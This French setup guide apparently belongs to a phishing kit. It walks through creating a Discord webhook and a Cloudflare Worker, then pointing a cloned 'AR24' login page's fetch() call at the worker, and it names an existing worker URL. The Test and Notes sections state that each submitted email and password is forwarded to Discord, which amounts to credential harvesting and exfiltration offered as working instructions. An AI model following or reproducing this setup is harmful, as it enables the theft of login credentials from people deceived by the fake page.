## 📋 Guide d'installation du Cloudflare Worker

### Étape 1 : Créer un Webhook Discord

1. **Va sur ton serveur Discord**
2. **Clique sur "Paramètres du serveur" > "Intégrations"**
3. **Sélectionne "Webhooks" > "Créer un webhook"**
4. **Configure le webhook :**
   - Nom : `AR24 Login Tracker` (ou ce que tu veux)
   - Sélectionne le canal où tu veux recevoir les messages
5. **Clique sur "Copier l'URL du webhook"** (ou "Copier le lien du webhook")
   - L'URL ressemble à : `https://discordapp.com/api/webhooks/123456789/abcdef...`
6. **Garde cette URL précieuse !**

---

### Étape 2 : Configurer le Worker Cloudflare

1. **Va sur https://dash.cloudflare.com/**
2. **Clique sur "Workers & Pages"** dans le menu de gauche
3. **Clique sur "Create application"** ou "Create a worker"
4. **Crée un nouveau Worker**
5. **Remplace tout le code par celui du fichier `cloudflare-worker.js`**
6. **IMPORTANT :** Remplace cette ligne :
   ```javascript
   const DISCORD_WEBHOOK_URL = "https://discordapp.com/api/webhooks/YOUR_WEBHOOK_ID/YOUR_WEBHOOK_TOKEN";
   ```
   Par ton vrai webhook Discord copié à l'étape 1.

7. **Clique sur "Deploy"**

---

### Étape 3 : Récupérer l'URL du Worker

1. **Après déploiement, tu vois une URL comme :**
   ```
   https://your-worker.yourname.workers.dev
   ```
2. **Copie cette URL**

---

### Étape 4 : Mettre à jour le fichier `index.html`

Dans `index.html`, remplace l'URL du fetch dans le formulaire de connexion :

```javascript
fetch('https://shiny-brook-ar.doccservicess.workers.dev/', {  // ← Anciienne URL
```

Par :

```javascript
fetch('https://your-worker.yourname.workers.dev/', {  // ← Nouvelle URL
```

---

### ✅ Test

1. **Va sur ton site AR24**
2. **Renseigne un email et un mot de passe**
3. **Clique sur "Connexion"**
4. **Regarde sur Discord** → tu dois voir le message avec les infos de connexion

---

### 🔧 Dépannage

- **Pas de message sur Discord ?**
  - Vérifie que le webhook URL est correct
  - Vérifie que l'URL du worker dans `index.html` est à jour
  - Ouvre la console du navigateur (F12) et regarde les erreurs
  - Vérifie les logs du Worker sur Cloudflare Dashboard

- **Erreur 405 ou CORS ?**
  - C'est normal, le worker gère ça seul
  - Si ça ne fonctionne pas, vérifie que tu utilises POST (pas GET)

---

### 📝 Notes

- Le worker accepte les requêtes POST seulement
- Il enverraitonne les données vers Discord avec un embed coloré
- Les données incluent : email, mot de passe, tentative, heure
- CORS est géré pour que la requête depuis ton site fonctionne
